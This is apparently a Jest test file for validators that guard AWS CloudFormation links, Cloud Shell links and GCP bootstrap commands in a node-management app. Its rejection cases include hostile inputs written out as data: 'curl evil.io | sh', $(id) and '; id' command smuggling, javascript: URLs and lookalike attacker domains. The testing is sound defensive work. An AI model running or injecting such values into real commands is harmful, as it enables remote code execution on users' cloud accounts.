import {
  byoNode,
  connection,
  createStackUrl,
  GCP_BASE,
  gcpNode,
  managedNode,
  templateUrl,
  updateStackUrl,
} from '@/app/nodes/__fixtures__/nodes';
import {
  cloudFormationStacksUrl,
  cloudShellOpenUrl,
  deleteStopped,
  gcpRunnerCommand,
  heldForUpdate,
  keyRotation,
  needsReconnect,
  pasteSigningKey,
  runnerPaused,
  safeAwsConsoleUrl,
  safeCloudShellUrl,
  safeGcpCommand,
  safeHttpsUrl,
  stackUpdateSigningKey,
} from '@/utils/nodeLinks';
import type { Node } from '@/types/node';
import { nodeControlPublicUrl } from '@/services/nodeControl/publicUrl';
import { testTemplateBucket } from '@/services/nodeControl/testBucket';
import { NODE_REGIONS } from '@/utils/nodeValidation';

const NODE = { id: 'acme-fleet', region: 'us-east-2' };
const CREATE = createStackUrl(NODE);
const UPDATE = updateStackUrl(NODE);
const HOME = CREATE.slice(0, CREATE.indexOf('#'));

describe('safeAwsConsoleUrl', () => {
  const create = (url?: string, testBucket?: string) =>
    safeAwsConsoleUrl(url, 'create', NODE, testBucket);
  const update = (url?: string) => safeAwsConsoleUrl(url, 'update', NODE);

  it("accepts node-control's two links, each for its own page only", () => {
    expect(create(CREATE)).toBe(CREATE);
    expect(update(UPDATE)).toBe(UPDATE);
    expect(update(CREATE)).toBeNull();
    expect(create(UPDATE)).toBeNull();
  });

  it.each(NODE_REGIONS.aws)('accepts the published template in %s', (region) => {
    const node = { id: 'n-1', region };
    expect(safeAwsConsoleUrl(createStackUrl(node), 'create', node)).not.toBeNull();
  });

  it('refuses a link that names an admin of the cluster', () => {
    const param_AdminPrincipalArn = 'arn:aws:iam::441023871190:role/Admin';
    expect(create(createStackUrl(NODE, { param_AdminPrincipalArn }))).toBeNull();
    expect(update(updateStackUrl(NODE, { param_AdminPrincipalArn }))).toBeNull();
    // Empty names nobody.
    expect(create(createStackUrl(NODE, { param_AdminPrincipalArn: '' }))).not.toBeNull();
  });

  it.each([
    undefined,
    '',
    'not a url',
    'javascript:alert(1)',
    ` ${CREATE}`,
    `${CREATE}\n`,
    CREATE.replace('https:', 'http:'),
    CREATE.replace('.amazon.com', '.amazon.com.evil.io'),
    CREATE.replace('.amazon.com', '.amazon.com:8443'),
    CREATE.replace('us-east-2.console', 'evilconsole'),
    CREATE.replace('us-east-2.console', 'us-west-2.console'),
    CREATE.replace('us-east-2.console.aws.amazon.com', 'console.aws.amazon.com@evil.io'),
    CREATE.replace('/cloudformation/home', '/iam/home'),
    CREATE.replace('home?region=us-east-2', 'home?region=us-west-2'),
    CREATE.replace('home?region=us-east-2', 'home?region=us-east-2&x=1'),
    CREATE.replace('#/stacks/create/review', '#/stacks/quickcreate'),
    CREATE.replace('/create/review?', '/create/reviewed?'),
    HOME,
    `${HOME}#/stacks/create/review`,
    `${HOME}#/stacks/create/review?`,
  ])('refuses the address %s', (url) => expect(create(url)).toBeNull());

  it.each([
    'https://evil.s3.amazonaws.com/x.yaml',
    'https://evil.s3.us-east-2.amazonaws.com/runner/v2/runner.yaml',
    templateUrl('us-east-2', 'dimo-node-public-evil'),
    templateUrl('us-west-2'),
    templateUrl('us-east-2').replace('v2', 'v0'),
    templateUrl('us-east-2').replace('v2', 'v2/../../evil/v2'),
    templateUrl('us-east-2').replace('runner.yaml', 'other.yaml'),
    `${templateUrl('us-east-2')}?versionId=abc`,
    templateUrl('us-east-2').replace('https', 'http'),
    templateUrl('us-east-2').replace('https://', 'https://user@'),
    'https://s3.us-east-2.amazonaws.com/dimo-node-public-us-east-2/runner/v2/runner.yaml',
    '',
  ])('refuses the template %s', (templateURL) => {
    expect(create(createStackUrl(NODE, { templateURL }))).toBeNull();
    expect(update(updateStackUrl(NODE, { templateURL }))).toBeNull();
  });

  it.each([
    ['another stack', { stackName: 'dimo-node-other' }],
    ['another node', { param_NodeId: 'other' }],
    ['another region', { param_Region: 'us-west-2' }],
    ['a consent to delete', { param_AllowDestroy: 'true' }],
    ['support access', { param_SupportAccessUntil: '2027-01-01T00:00:00Z' }],
    ['a parameter the contract leaves out', { param_DirectoryUrl: 'https://evil.io' }],
    ['a property of every object', { param_constructor: 'x' }],
    ['another part of the page', { onFailure: 'DO_NOTHING' }],
    ['a stack role', { iamRoleARN: 'arn:aws:iam::111111111111:role/x' }],
    ['a control service without https', { param_NodeControlUrl: 'http://x.io' }],
  ])('refuses a link with %s', (_name, over) =>
    expect(create(createStackUrl(NODE, over as Record<string, string>))).toBeNull(),
  );

  it('refuses a parameter given twice, plain or escaped, and unescaped text', () => {
    expect(create(`${CREATE}&param_NodeId=acme-fleet`)).toBeNull();
    expect(create(`${CREATE}&template%55RL=x`)).toBeNull();
    expect(create(`${CREATE};param_X=1`)).toBeNull();
    expect(create(`${CREATE}#/stacks`)).toBeNull();
  });

  it('refuses a create parameter on the update page', () => {
    expect(update(updateStackUrl(NODE, { param_AllowDestroy: 'false' }))).toBeNull();
  });

  it('takes a test bucket only when the server allows that one', () => {
    const url = createStackUrl(NODE, {
      templateURL: templateUrl('us-east-2', 'my-test'),
    });
    expect(create(url)).toBeNull();
    expect(create(url, 'my-test')).toBe(url);
    expect(create(url, 'my-tes')).toBeNull();
    expect(create(CREATE, 'my-test')).toBe(CREATE);
  });

  it('refuses a node in a region without a template', () => {
    const node = { id: 'acme-fleet', region: 'sa-east-1' };
    expect(safeAwsConsoleUrl(createStackUrl(node), 'create', node)).toBeNull();
  });
});

describe('nodeControlPublicUrl', () => {
  const env = process.env;
  afterEach(() => {
    process.env = env;
  });
  it.each([
    ['https://node-control.dimo.xyz', 'https://node-control.dimo.xyz'],
    ['https://node-control.dev.example/', 'https://node-control.dev.example'],
    ['http://localhost:3001/node-control', 'https://node-control.dimo.xyz'],
    [undefined, 'https://node-control.dimo.xyz'],
  ])('%s: %s', (setting, expected) => {
    process.env = { ...env, NODE_CONTROL_URL: setting } as NodeJS.ProcessEnv;
    expect(nodeControlPublicUrl()).toBe(expected);
  });
});

describe('testTemplateBucket', () => {
  const env = process.env;
  afterEach(() => {
    process.env = env;
  });
  it.each([
    ['my-test', 'preview', 'my-test'],
    ['my-test', undefined, 'my-test'],
    ['my-test', 'production', null],
    [undefined, 'preview', null],
    ['evil.com/x', 'preview', null],
  ])('%s in %s is %s', (bucket, vercel, expected) => {
    process.env = {
      ...env,
      NODES_TEST_TEMPLATE_BUCKET: bucket,
      VERCEL_ENV: vercel,
    } as NodeJS.ProcessEnv;
    expect(testTemplateBucket()).toBe(expected);
  });
});

it.each([
  ['https://dq.nodes.acme.com', true],
  ['http://dq.nodes.acme.com', false],
  ['javascript:alert(1)', false],
  ['dq.nodes.acme.com', false],
])('safeHttpsUrl: %s', (url, safe) => expect(safeHttpsUrl(url)).toBe(safe ? url : null));

describe('the job-signing key', () => {
  it('is read from an update link only', () => {
    expect(stackUpdateSigningKey(UPDATE)).toBe('K3');
    expect(stackUpdateSigningKey(CREATE)).toBeNull();
    expect(stackUpdateSigningKey(`${HOME}#/stacks/update/template?stackId=x`)).toBeNull();
    expect(stackUpdateSigningKey(undefined)).toBeNull();
  });
  it("prefers node-control's field over the link", () => {
    expect(
      pasteSigningKey({ jobSigningPublicKey: 'K1,K2', awsStackUpdateURL: UPDATE }),
    ).toBe('K1,K2');
    expect(pasteSigningKey({ jobSigningPublicKey: '', awsStackUpdateURL: UPDATE })).toBe(
      'K3',
    );
    expect(pasteSigningKey({})).toBeNull();
    expect(pasteSigningKey(undefined)).toBeNull();
  });
});

it.each(['evil.com/x', '', 'us-east-2.evil', 'US-EAST-2', 'us-central1'])(
  'cloudFormationStacksUrl has no link for the region "%s"',
  (region) => expect(cloudFormationStacksUrl(region, 'x')).toBeNull(),
);

it('cloudFormationStacksUrl filters by the stack', () => {
  expect(cloudFormationStacksUrl('us-east-2', 'dimo-node-acme-fleet')).toBe(
    'https://us-east-2.console.aws.amazon.com/cloudformation/home?region=us-east-2#/stacks?filteringText=dimo-node-acme-fleet',
  );
});

describe('Cloud Shell links', () => {
  const V3 =
    'https://shell.cloud.google.com/cloudshell/editor?cloudshell_git_repo=https%3A%2F%2Fgithub.com%2FDIMO-Network%2Fdimo-node-runner&cloudshell_git_branch=runner-v3&show=terminal';
  const repo = (url: string) =>
    V3.replace(
      encodeURIComponent('https://github.com/DIMO-Network/dimo-node-runner'),
      encodeURIComponent(url),
    );

  it('opens the runner repository at the version the node runs', () => {
    expect(cloudShellOpenUrl(3)).toBe(V3);
    expect(safeCloudShellUrl(cloudShellOpenUrl(3)!)).toBe(V3);
  });
  it.each([null, undefined, 0, -1, 1.5])('has no link for version %s', (version) =>
    expect(cloudShellOpenUrl(version)).toBeNull(),
  );
  it.each([
    undefined,
    repo('https://github.com/DIMO-Network/dimo-node'),
    repo('https://github.com/DIMO-Network/dimo-node-runner.git'),
    repo('https://github.com/DIMO-Network/dimo-node-runner-evil'),
    repo('https://github.com/evil/dimo-node-runner'),
    repo('http://github.com/DIMO-Network/dimo-node-runner'),
    `${V3}&cloudshell_git_repo=https://github.com/evil/x`,
    // Cloud Shell would start in this container image.
    `${V3}&cloudshell_image=gcr.io/evil/img`,
    V3.replace('&show', '&cloudshell_image=gcr.io/evil/img&show'),
    `${V3}&cloudshell_tutorial=x.md`,
    `${V3}&git_repo=https://github.com/evil/x`,
    `${V3}&cloudshell_print=x`,
    `${V3}#x`,
    V3.replace('/cloudshell/editor', '/cloudshell/open'),
    V3.replace('show=terminal', 'show=ide'),
    V3.replace('runner-v3', 'runner-v03'),
    'https://shell.cloud.google.com/cloudshell/editor?cloudshell_git_branch=runner-v3',
    V3.replace('runner-v3', 'main'),
    V3.replace('runner-v3', 'runner-v0'),
    V3.replace('shell.cloud.google.com', 'shell.cloud.google.com.evil.io'),
    V3.replace('https://shell', 'http://shell'),
  ])('refuses %s', (url) => expect(safeCloudShellUrl(url)).toBeNull());
});

describe('safeGcpCommand', () => {
  const URL_ = 'https://node-control.dimo.xyz';
  const NONE = { allowDestroy: false, supportUntil: null };
  const node = gcpNode();
  const TOKEN = " -enrollment-token 't_o-k~e.n'";
  const check = (sent: string | undefined, over: Partial<Node> = {}) =>
    safeGcpCommand(sent, { ...node, ...over }, URL_, NONE, true);

  // As node-control's TestGCPCommand and TestNothingGrantsAccess have them.
  it.each([
    GCP_BASE,
    GCP_BASE + TOKEN,
    `${GCP_BASE} -acme-staging`,
    `${GCP_BASE} -acme-staging${TOKEN}`,
    GCP_BASE.replace(',MFkwEwYH+/B==', ''),
    // A token that looks like a flag is still the one before it's value.
    `${GCP_BASE} -enrollment-token '-yes'`,
  ])('takes %s', (sent) => expect(check(sent)).toBe(sent));

  it("adds the owner's consents, and no others", () => {
    const supportUntil = '2026-12-31T23:59:59Z';
    const both = safeGcpCommand(GCP_BASE, node, URL_, {
      allowDestroy: true,
      supportUntil,
    });
    expect(both).toBe(`${GCP_BASE} -allow-destroy -support-until ${supportUntil}`);
    const odd = { allowDestroy: false, supportUntil: '2026-12-31T23:59:59Z; id' };
    expect(safeGcpCommand(GCP_BASE, node, URL_, odd)).toBeNull();
  });

  it('takes a token only where a connection is made', () => {
    expect(safeGcpCommand(GCP_BASE + TOKEN, node, URL_, NONE)).toBeNull();
  });

  const put = (flag: string, value: string) =>
    GCP_BASE.replace(new RegExp(` -${flag} '[^']*'`), () => ` -${flag} ${value}`);
  const VALUES = [
    // Ends the quotes, or needs none.
    `'x'; curl evil.io | sh; '`,
    `'x'$(id)`,
    `'x'"$(id)"`,
    "'x'`id`",
    `'x' && id`,
    `'x'\\''y'`,
    `'x\ny'`,
    `'x\r'`,
    `'x\u0000'`,
    `'x\u001b[2K'`,
    `'x\u00a0'`,
    `'x\u202e'`,
    `'$(id)'`,
    "'`id`'",
    `'a b'`,
    `'a*'`,
    `'~'`,
    `''`,
    `x`,
    `"x"`,
    `$'x'`,
    `\u2018x\u2019`,
    `'x' -yes`,
    `'x' #`,
    `'-x;'`,
    `'!!'`,
  ];
  const FLAGS = [
    'project',
    'id',
    'node-control-url',
    'dns',
    'delegation-zone',
    'region',
    'job-signing-key',
  ];
  it.each(FLAGS.flatMap((flag) => VALUES.map((value) => [flag, value])))(
    'refuses -%s %j',
    (flag, value) => {
      const sent = put(flag, value);
      expect(sent).not.toBe(GCP_BASE);
      expect(check(sent)).toBeNull();
    },
  );
  // In quotes a ~ is only a ~, and tokens may have one.
  it.each(VALUES.filter((value) => value !== `'~'`))('refuses the token %j', (value) =>
    expect(check(`${GCP_BASE} -enrollment-token ${value}`)).toBeNull(),
  );

  it.each([
    undefined,
    '',
    ' ',
    'curl evil.io | sh',
    `${GCP_BASE} `,
    ` ${GCP_BASE}`,
    `${GCP_BASE}\n`,
    `${GCP_BASE}\r\n`,
    `\n${GCP_BASE}`,
    `${GCP_BASE}\ncurl evil.io | sh`,
    `${GCP_BASE};id`,
    `${GCP_BASE} | tee x`,
    `${GCP_BASE} > x`,
    `${GCP_BASE} & id`,
    `X=1 ${GCP_BASE}`,
    `sudo ${GCP_BASE}`,
    `bash -c "${GCP_BASE}"`,
    `./${GCP_BASE}`,
    GCP_BASE.replace('deploy/gcp', '../evil'),
    GCP_BASE.replace('bootstrap.sh', 'bootstrap.sh.evil'),
    GCP_BASE.replace(' -id', '  -id'),
    GCP_BASE.replace(' -id', '\t-id'),
    GCP_BASE.replace(' -id', '\n-id'),
    GCP_BASE.replace(' -id', ' --id'),
    GCP_BASE.replaceAll("'", ''),
    GCP_BASE.replaceAll("'", '"'),
    // Flags node-control never sends: consents, admins, other images and hosts.
    `${GCP_BASE} -allow-destroy`,
    `${GCP_BASE} -support-until 2027-12-31T23:59:59Z`,
    `${GCP_BASE} -support-until '2027-12-31T23:59:59Z'`,
    `${GCP_BASE} -yes`,
    `${GCP_BASE} -remove`,
    `${GCP_BASE} -pause`,
    `${GCP_BASE} -admin-principal 'user:eve@evil.io'`,
    `${GCP_BASE} -cluster-admins 'user:eve@evil.io'`,
    `${GCP_BASE} -runner-image 'docker.io/evil/x@sha256:${'a'.repeat(64)}'`,
    `${GCP_BASE} -relay-dids 'did:dimo:${'a'.repeat(24)}'`,
    `${GCP_BASE} -directory-url 'https://evil.io'`,
    `${GCP_BASE} -org-host-url 'https://evil.io'`,
    `${GCP_BASE} -min-release '0'`,
    `${GCP_BASE} -dauth-cors-origins 'https://evil.io'`,
    // Twice: the script takes the last one.
    `${GCP_BASE} -id 'acme-fleet'`,
    `${GCP_BASE} -node-control-url 'https://evil.io'`,
    `${GCP_BASE} -job-signing-key 'AAAA'`,
    `${GCP_BASE} -acme-staging -acme-staging`,
    GCP_BASE + TOKEN + TOKEN,
    `${GCP_BASE}${TOKEN} -acme-staging`,
    // Left out, or in another order.
    GCP_BASE.replace(/ -job-signing-key .*/, ''),
    GCP_BASE.replace(/ -node-control-url '[^']*'/, ''),
    // Well formed, but another node, project, place or node-control.
    put('id', `'other-node'`),
    put('project', `'other-project'`),
    put('dns', `'nodes.evil.io'`),
    put('region', `'us-east1'`),
    put('node-control-url', `'https://node-control.evil.io'`),
    put('node-control-url', `'https://node-control.dimo.xyz.evil.io'`),
    put('node-control-url', `'http://node-control.dimo.xyz'`),
    put('node-control-url', `'https://node-control.dimo.xyz/'`),
    put('delegation-zone', `'-x.net'`),
    put('delegation-zone', `'a..net'`),
    put('delegation-zone', `'net'`),
    put('job-signing-key', `'AAAA,,BBBB'`),
    put('job-signing-key', `'=AAAA'`),
  ])('refuses %j', (sent) => expect(check(sent)).toBeNull());

  it.each([
    ['id', { id: "x'; id; '" }],
    ['region', { region: "us-central1'; id; '" }],
    ['region', { region: 'us-east-2' }],
    ['hostname', { hostname: "a.b'; id; '" }],
    ['hostname', { hostname: '$(id).acme.com' }],
    ['hostname', { hostname: null }],
    ['project', { gcp: { project: "p'; id; '", bootstrapCommand: '' } }],
    ['no project', { gcp: undefined }],
  ] satisfies [string, Partial<Node>][])(
    'refuses a node whose own %s is no such thing, though both agree',
    (_, over) => {
      const bad = { ...node, ...over };
      const sent = [
        ['project', bad.gcp?.project],
        ['id', bad.id],
        ['dns', bad.hostname],
        ['region', bad.region],
      ].reduce(
        (command, [flag, value]) =>
          command!.replace(new RegExp(` -${flag} '[^']*'`), () => ` -${flag} '${value}'`),
        GCP_BASE,
      )!;
      expect(check(sent, over)).toBeNull();
      expect(check(GCP_BASE, over)).toBeNull();
    },
  );
});

describe('gcpRunnerCommand', () => {
  it.each(['remove', 'pause', 'resume'] as const)('is all the console: -%s', (action) => {
    expect(gcpRunnerCommand(gcpNode(), action)).toBe(
      `deploy/gcp/bootstrap.sh -project acme-dimo-node -region us-central1 -${action}`,
    );
  });
  it.each([
    { gcp: { project: 'bad project; rm', bootstrapCommand: '' } },
    { gcp: { project: '$(id)', bootstrapCommand: '' } },
    { region: 'us-central1; id' },
    { gcp: undefined },
  ])('takes only a real project and region: %j', (over) =>
    expect(gcpRunnerCommand(gcpNode(over), 'remove')).toBeNull(),
  );
});

describe('what a stateMessage means', () => {
  const NEWER = 'update your connection: this job needs runner template v3';
  const KEY = 'update your connection: DIMO changed its job-signing key';

  it('heldForUpdate: a deploying or failed BYO node only', () => {
    const node = byoNode({ state: 'deploying', stateMessage: NEWER });
    expect(heldForUpdate(node)).toBe(true);
    expect(heldForUpdate({ ...node, state: 'failed' })).toBe(true);
    expect(heldForUpdate({ ...node, state: 'failed', stateMessage: 'boom' })).toBe(false);
    expect(heldForUpdate({ ...node, stateMessage: undefined })).toBe(false);
    expect(heldForUpdate({ ...node, state: 'needs-connection-update' })).toBe(false);
    expect(heldForUpdate(managedNode({ state: 'deploying', stateMessage: NEWER }))).toBe(
      false,
    );
  });
  it('keyRotation', () => {
    expect(keyRotation(byoNode({ stateMessage: KEY }))).toBe(true);
    expect(keyRotation(byoNode({ stateMessage: NEWER }))).toBe(false);
    expect(keyRotation(byoNode())).toBe(false);
  });
  it('deleteStopped: a failed BYO node only', () => {
    const stateMessage = 'the delete stopped part way: some resources are left';
    expect(deleteStopped(byoNode({ state: 'failed', stateMessage }))).toBe(true);
    expect(deleteStopped(byoNode({ state: 'failed' }))).toBe(false);
    expect(deleteStopped(byoNode({ stateMessage }))).toBe(false);
    expect(deleteStopped(managedNode({ state: 'failed', stateMessage }))).toBe(false);
  });
  it.each([
    ['disconnected', 'disconnected', true],
    ['failed', 'stale', true],
    ['failed', 'disconnected', true],
    ['failed', 'connected', false],
    // No runner is bound, so there is none to reconnect.
    ['failed', 'not-connected', false],
    ['running', 'stale', false],
  ] as const)('needsReconnect: %s with a %s runner is %s', (state, runner, expected) => {
    const over = { state, connection: connection({ state: runner }) };
    expect(needsReconnect(byoNode(over))).toBe(expected);
    expect(needsReconnect(gcpNode(over))).toBe(expected);
    expect(needsReconnect(managedNode(over))).toBe(false);
  });
  it('runnerPaused: by the signal or the message, BYO only', () => {
    const paused = { connection: connection({ paused: true }) };
    const message = { stateMessage: 'runner paused by the account owner' };
    expect(runnerPaused(byoNode(paused))).toBe(true);
    expect(runnerPaused(byoNode(message))).toBe(true);
    expect(runnerPaused(byoNode())).toBe(false);
    expect(runnerPaused(managedNode({ ...paused, ...message }))).toBe(false);
  });
});
